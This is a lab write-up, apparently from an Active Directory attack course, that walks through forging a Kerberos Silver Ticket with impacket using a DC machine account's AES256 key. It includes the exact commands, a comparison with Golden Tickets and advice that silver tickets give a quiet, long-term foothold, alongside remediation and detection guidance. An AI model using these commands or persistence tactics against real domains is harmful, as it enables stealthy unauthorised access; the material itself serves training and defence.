# Silver Ticket

**Task 9**
**Technique:** T1558.002 Silver Ticket
**Attacker:** Kali `192.168.77.2` · **DC:** ws08-dc `192.168.77.53` · **Key used:** WS08-DC$ AES256 (from Task 7)

## Overview

A Silver Ticket is a forged service ticket (TGS), signed with a service account's key rather than with `krbtgt`. Here the service is `cifs/ws08-dc.ws08.local`, the SMB file service on the DC, which runs as the DC machine account `WS08-DC$`, whose AES256 key was recovered by DCSync in Task 7. Because a service decrypts an incoming ticket with its own key and trusts the PAC inside, holding that key means the ticket can be written directly, with no KDC involvement at all. This is the stealthiest artifact in the module: no AS-REQ, no TGS-REQ, nothing for a defender to correlate at the KDC. As with the Golden Ticket, this KDC rejects RC4, so the AES256 key is used. The same `+8h` clock offset applies.

## Steps

### 1. Forge the Silver Ticket

Unlike the Golden (a TGT), this forges a service ticket with `-spn`, signed with the DC machine account's key:

```
cd /tmp
faketime -f '+8h' impacket-ticketer \
    -aesKey 6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7 \
    -domain-sid S-1-5-21-308431957-3598334045-657958698 \
    -domain ws08.local -spn cifs/ws08-dc.ws08.local -user-id 500 -groups 512 Administrator
```

<img width="884" height="329" alt="ticketer forging the cifs/ws08-dc silver ticket signed with the DC machine AES256 key" src="https://github.com/user-attachments/assets/e1d2c8a4-47fc-4658-a679-0988c7437d8a" />

### 2. Rename to preserve the Golden ticket cache

`ticketer` writes `Administrator.ccache` by default, which would overwrite the Golden ticket from Task 8, so it is renamed:

```
mv Administrator.ccache Administrator_silver.ccache
```

<img width="519" height="65" alt="renaming the forged ticket to Administrator_silver.ccache" src="https://github.com/user-attachments/assets/fdb13388-f5ff-4638-926f-88b541a90e85" />

### 3. Inspect the forged ticket

Passing the DC machine AES256 key with `--aes` decrypts the PAC:

```
impacket-describeTicket Administrator_silver.ccache \
    --aes 6aeaff68357aea217ac90d7591c108a0ba45f679b9650fb511718b6674dff2f7
```

<img width="904" height="962" alt="describeTicket showing Service Name cifs/ws08-dc.ws08.local, etype 18, and the forged Administrator PAC" src="https://github.com/user-attachments/assets/afad9693-2510-4ad5-a901-de99daac2184" />

The forge and this describeTicket output are the evidence for this task. The key lines:

| Field | Value |
|---|---|
| Service Name | `cifs/ws08-dc.ws08.local` |
| Encryption type | `aes256_cts_hmac_sha1_96` (etype 18) |
| User Name | Administrator |
| User RID / Group | 500 / 512 (decoded: Domain Admins) |
| Lifetime | 2026 to 2036, roughly 10 years |

Unlike the Golden, the Service Name is a specific SPN rather than `krbtgt`, which is what scopes this ticket to one service on one host.

## Why it is stealthy

Recall step 3 of the Kerberos exchange: the service decrypts the ticket with its own key and trusts the PAC. If the service's key is held, the ticket can be written directly and the service cannot tell the difference. The KDC is out of the loop entirely, with no AS-REQ or TGS-REQ generated, so there is nothing at the KDC for a defender to correlate. The only remaining artifact is the service-side logon (event ID 4624 type 3), potentially for a username that does not exist.

## Golden vs Silver

| | Golden Ticket | Silver Ticket |
|---|---|---|
| Forges | a TGT (step 1) | a service ticket (step 2) |
| Signed with | the krbtgt key | the service/machine account key (WS08-DC$) |
| Scope | the whole domain: any user, service, host | one service on one host |
| KDC contact | TGS requests occur (4769) | none, fully offline |
| Stealth | impossible lifetime, odd PAC claims | near-invisible at the KDC |
| Killed by | krbtgt double rotation | changing that service/machine password |
| Requires | a DA-level secret (krbtgt) | a single service or machine hash |

A Golden Ticket is the tool for a one-time, wide-scope grab: signed with `krbtgt`, it impersonates anyone to any service across the whole domain, so an attacker can take everything in a single pass, and the noisy 10-year lifetime and TGS requests do not matter for a quick in-and-out. A Silver Ticket is the tool for years-long residency: it touches the KDC not at all, leaving only an ambiguous service-side logon, and it survives `krbtgt` rotation because it is tied to one service's own key, dying only if that specific service or machine password is changed, which rarely happens. One silver per service is therefore a quiet, durable foothold, while the Golden is the loud master key.

## Remediation

- **Rotate service and machine account passwords.** Machine account passwords rotate automatically at scale, and gMSA handles service accounts; changing the key is the only thing that invalidates a silver forged with it.
- **Detect on service-side anomalies**, since the KDC sees nothing: logons for accounts that do not exist, or 4624 type 3 logons with no corresponding Kerberos authentication (4768/4769) in the record.

## Journal checkpoint

A Golden Ticket forges a TGT with the `krbtgt` key and grants domain-wide impersonation of any identity to any service, but its use still produces TGS requests and an obviously wrong lifetime. A Silver Ticket forges a single service ticket with that one service's key, is scoped to that service on that host, and reaches the KDC not at all, so it is far quieter but far narrower. For a one-time data grab the Golden is better, because its wide scope lets everything be taken at once and the noise does not matter for a brief operation. For years-long residency the Silver is better, because it leaves no KDC trace and survives `krbtgt` rotation, so a silver per service gives durable, near-invisible access that only a specific password change can revoke.
